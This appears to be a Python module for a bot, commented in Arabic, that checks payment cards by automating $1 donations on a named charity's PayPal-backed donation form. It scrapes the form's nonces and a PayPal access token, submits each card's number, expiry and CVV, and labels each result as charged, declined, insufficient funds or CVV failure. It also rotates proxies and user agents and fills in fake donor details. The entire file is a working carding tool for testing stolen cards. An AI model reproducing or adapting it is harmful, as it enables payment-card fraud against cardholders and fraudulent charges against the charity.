"""paypal_engine.py — بوابة PayPal Commerce $1 (scienceforthechurch.org) للبوت.
نسخة نظيفة من كود PayPal الأصلي، بدون CLI.
ترجع dict موحد: {status, card, message, elapsed, proxy, site}
"""
import asyncio
import base64
import json
import random
import re
import time

import requests

try:
    from requests_toolbelt.multipart.encoder import MultipartEncoder
    HAS_MULTIPART = True
except ImportError:
    HAS_MULTIPART = False

try:
    from user_agent import generate_user_agent
    HAS_UA = True
except ImportError:
    HAS_UA = False

requests.packages.urllib3.disable_warnings()

SITE = "scienceforthechurch.org"
DEV_NAME = "@RootWtad_CK"


# ═══════════════════════════════════════════════════════════════
# مساعدات
# ═══════════════════════════════════════════════════════════════
def _gen_ua():
    if HAS_UA:
        try:
            return generate_user_agent()
        except Exception:
            pass
    return random.choice([
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    ])


def mask(card):
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


def parse_card(raw):
    """يقبل كل التنسيقات ويرجع dict {cc, mm, yy, cvv} أو None."""
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None
    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    cc = re.sub(r"\D", "", cc)
    if not cc.isdigit() or not 13 <= len(cc) <= 19:
        return None
    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None
    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None
    return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}


# ═══════════════════════════════════════════════════════════════
# PayPalCommerce — نفس الكود الأصلي
# ═══════════════════════════════════════════════════════════════
class PayPalCommerce:
    def __init__(self, proxy=None):
        self.r = requests.Session()
        self.ua = _gen_ua()
        self.url = SITE
        self.proxy = proxy
        if proxy:
            self.r.proxies.update(proxy)

    def Key(self):
        try:
            headers = {"user-agent": self.ua}
            response = self.r.get(
                f"https://{self.url}/donate/",
                headers=headers,
                timeout=15,
                verify=False,
            )
            self.id_form1 = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text).group(1)
            self.id_form2 = re.search(r'name="give-form-id" value="(.*?)"', response.text).group(1)
            self.nonec = re.search(r'name="give-form-hash" value="(.*?)"', response.text).group(1)
            enc = re.search(r'"data-client-token":"(.*?)"', response.text).group(1)
            dec = base64.b64decode(enc).decode("utf-8")
            self.au = re.search(r'"accessToken":"(.*?)"', dec).group(1)
            return True
        except Exception:
            return False

    def Krs(self, ccx):
        ccx = ccx.strip()
        parts = re.findall(r"\d+", ccx)
        if len(parts) < 3:
            return "INVALID_FORMAT"
        n, mm, yy, cvc = parts[0], parts[1].zfill(2), parts[2], parts[3] if len(parts) > 3 else "000"
        if len(yy) == 4:
            yy = yy[2:]

        try:
            headers = {
                "origin": f"https://{self.url}",
                "referer": f"https://{self.url}/donate/",
                "user-agent": self.ua,
                "x-requested-with": "XMLHttpRequest",
            }
            data = {
                "give-honeypot": "",
                "give-form-id-prefix": self.id_form1,
                "give-form-id": self.id_form2,
                "give-form-title": "",
                "give-current-url": f"https://{self.url}/donate/",
                "give-form-url": f"https://{self.url}/donate/",
                "give-form-minimum": "1.00",
                "give-form-maximum": "999999.99",
                "give-form-hash": self.nonec,
                "give-price-id": "3",
                "give-recurring-logged-in-only": "",
                "give-logged-in-only": "1",
                "_give_is_donation_recurring": "0",
                "give_recurring_donation_details": '{"give_recurring_option":"yes_donor"}',
                "give-amount": "1.00",
                "give_stripe_payment_method": "",
                "payment-mode": "paypal-commerce",
                "give_first": "SKARR",
                "give_last": "CHECKER",
                "give_email": "skarr@proton.me",
                "card_name": "SKARR USER",
                "card_exp_month": "",
                "card_exp_year": "",
                "give_action": "purchase",
                "give-gateway": "paypal-commerce",
                "action": "give_process_donation",
                "give_ajax": "true",
            }
            self.r.post(
                f"https://{self.url}/wp-admin/admin-ajax.php",
                headers=headers, data=data, timeout=15, verify=False)

            if not HAS_MULTIPART:
                return "MISSING_DEPENDENCY (requests_toolbelt)"

            data_multipart = MultipartEncoder({
                "give-honeypot": (None, ""),
                "give-form-id-prefix": (None, self.id_form1),
                "give-form-id": (None, self.id_form2),
                "give-form-title": (None, ""),
                "give-current-url": (None, f"https://{self.url}/donate/"),
                "give-form-url": (None, f"https://{self.url}/donate/"),
                "give-form-minimum": (None, "1.00"),
                "give-form-maximum": (None, "999999.99"),
                "give-form-hash": (None, self.nonec),
                "give-price-id": (None, "3"),
                "give-recurring-logged-in-only": (None, ""),
                "give-logged-in-only": (None, "1"),
                "_give_is_donation_recurring": (None, "0"),
                "give_recurring_donation_details": (None, '{"give_recurring_option":"yes_donor"}'),
                "give-amount": (None, "1.00"),
                "give_stripe_payment_method": (None, ""),
                "payment-mode": (None, "paypal-commerce"),
                "give_first": (None, "SKARR"),
                "give_last": (None, "CHECKER"),
                "give_email": (None, "skarr@proton.me"),
                "card_name": (None, "SKARR USER"),
                "card_exp_month": (None, ""),
                "card_exp_year": (None, ""),
                "give-gateway": (None, "paypal-commerce"),
            })
            headers["content-type"] = data_multipart.content_type
            response = self.r.post(
                f"https://{self.url}/wp-admin/admin-ajax.php",
                params={"action": "give_paypal_commerce_create_order"},
                headers=headers, data=data_multipart, timeout=15, verify=False)

            try:
                tok = response.json()["data"]["id"]
            except Exception:
                return "DECLINED (no_order_id)"

            headers_paypal = {
                "authority": "cors.api.paypal.com",
                "accept": "*/*",
                "authorization": f"Bearer {self.au}",
                "braintree-sdk-version": "3.32.0-payments-sdk-dev",
                "content-type": "application/json",
                "origin": "https://assets.braintreegateway.com",
                "paypal-client-metadata-id": "7d9928a1f3f1fbc240cfd71a3eefe835",
                "referer": "https://assets.braintreegateway.com/",
                "user-agent": self.ua,
            }
            json_data = {
                "payment_source": {
                    "card": {
                        "number": n,
                        "expiry": f"20{yy}-{mm}",
                        "security_code": cvc,
                        "attributes": {"verification": {"method": "SCA_WHEN_REQUIRED"}},
                    }
                },
                "application_context": {"vault": False},
            }
            self.r.post(
                f"https://cors.api.paypal.com/v2/checkout/orders/{tok}/confirm-payment-source",
                headers=headers_paypal, json=json_data, timeout=15, verify=False)

            data_approve = MultipartEncoder({
                "give-honeypot": (None, ""),
                "give-form-id-prefix": (None, self.id_form1),
                "give-form-id": (None, self.id_form2),
                "give-form-title": (None, ""),
                "give-current-url": (None, f"https://{self.url}/donate/"),
                "give-form-url": (None, f"https://{self.url}/donate/"),
                "give-form-minimum": (None, "1.00"),
                "give-form-maximum": (None, "999999.99"),
                "give-form-hash": (None, self.nonec),
                "give-price-id": (None, "3"),
                "give-recurring-logged-in-only": (None, ""),
                "give-logged-in-only": (None, "1"),
                "_give_is_donation_recurring": (None, "0"),
                "give_recurring_donation_details": (None, '{"give_recurring_option":"yes_donor"}'),
                "give-amount": (None, "1.00"),
                "give_stripe_payment_method": (None, ""),
                "payment-mode": (None, "paypal-commerce"),
                "give_first": (None, "SKARR"),
                "give_last": (None, "CHECKER"),
                "give_email": (None, "skarr@proton.me"),
                "card_name": (None, "SKARR USER"),
                "card_exp_month": (None, ""),
                "card_exp_year": (None, ""),
                "give-gateway": (None, "paypal-commerce"),
            })
            headers["content-type"] = data_approve.content_type
            response = self.r.post(
                f"https://{self.url}/wp-admin/admin-ajax.php",
                params={"action": "give_paypal_commerce_approve_order", "order": tok},
                headers=headers, data=data_approve, timeout=15, verify=False)

            text = response.text
            if "true" in text or "sucsess" in text:
                return "Charge !"
            elif "INSUFFICIENT_FUNDS" in text or "Insufficient Funds" in text:
                return "Insufficient Funds"
            elif "CVV2_FAILURE" in text:
                return "Card Issuer Declined CVV"
            else:
                try:
                    err_data = response.json().get("data", {}).get("error", {})
                    if isinstance(err_data, dict) and "details" in err_data:
                        issue = err_data["details"][0].get("issue", "DECLINED")
                        return issue
                    elif isinstance(err_data, str):
                        try:
                            parsed = json.loads(err_data)
                            if "details" in parsed:
                                return parsed["details"][0].get("issue", "DECLINED")
                        except Exception:
                            return err_data
                    return "DECLINED"
                except Exception:
                    return "DECLINED"
        except Exception as e:
            return f"CONNECTION_ERROR ({str(e)[:60]})"


# ═══════════════════════════════════════════════════════════════
# PayPalChecker — غلاف async للبوت
# ═══════════════════════════════════════════════════════════════
class PayPalChecker:
    """واجهة async موحدة مع engine.ShopifyChecker."""

    async def check(self, cc, mm, yy, cvv, proxy=None, log=None):
        try:
            return await asyncio.wait_for(
                asyncio.to_thread(self._sync_check, cc, mm, yy, cvv, proxy, log),
                timeout=150.0
            )
        except asyncio.TimeoutError:
            return {
                "status": "ERROR",
                "card": mask(cc),
                "message": "انتهت المهلة (150s)",
                "price": "$1.00",
                "order": None,
                "elapsed": 150,
                "proxy": proxy or "direct",
                "site": SITE,
            }

    def _sync_check(self, cc, mm, yy, cvv, proxy, log):
        t0 = time.time()
        result = {
            "status": "ERROR",
            "card": mask(cc),
            "message": "",
            "price": "$1.00",
            "order": None,
            "elapsed": 0,
            "proxy": proxy or "direct",
            "site": SITE,
        }

        def _log(msg):
            if log:
                try:
                    log(msg)
                except Exception:
                    pass

        # تحويل البروكسي إلى dict
        proxy_dict = None
        if proxy:
            if proxy.startswith("http://") or proxy.startswith("https://"):
                proxy_dict = {"http": proxy, "https": proxy}
            elif "@" in proxy:
                proxy_dict = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
            elif proxy.count(":") == 3:
                ip, port, user, pwd = proxy.split(":")
                p = f"http://{user}:{pwd}@{ip}:{port}"
                proxy_dict = {"http": p, "https": p}
            else:
                proxy_dict = {"http": f"http://{proxy}", "https": f"http://{proxy}"}

        card_str = f"{cc}|{mm}|{yy}|{cvv}"

        try:
            gate = PayPalCommerce(proxy_dict)
            if not gate.Key():
                result["message"] = "فشل جلب المفاتيح (الموقع محظور أو تغيّر)"
                result["elapsed"] = int(time.time() - t0)
                return result

            res = gate.Krs(card_str)
            _log(f"PayPal result: {res}")

            # تصنيف
            res_lower = (res or "").lower()
            if "charge" in res_lower or "success" in res_lower:
                result["status"] = "CHARGED"
                result["message"] = "تم الشحن $1"
            elif "insufficient" in res_lower:
                result["status"] = "DECLINED"
                result["message"] = "رصيد غير كافٍ"
            elif "cvv" in res_lower:
                result["status"] = "DECLINED"
                result["message"] = "CVV خاطئ"
            elif "connection_error" in res_lower or "timeout" in res_lower:
                result["status"] = "ERROR"
                result["message"] = res
            elif "missing_dependency" in res_lower:
                result["status"] = "ERROR"
                result["message"] = "مكتبة requests_toolbelt مفقودة"
            else:
                result["status"] = "DECLINED"
                result["message"] = res or "مرفوضة"

            result["elapsed"] = int(time.time() - t0)
            return result

        except Exception as e:
            result["message"] = f"خطأ: {type(e).__name__}: {str(e)[:80]}"
            result["elapsed"] = int(time.time() - t0)
            return result
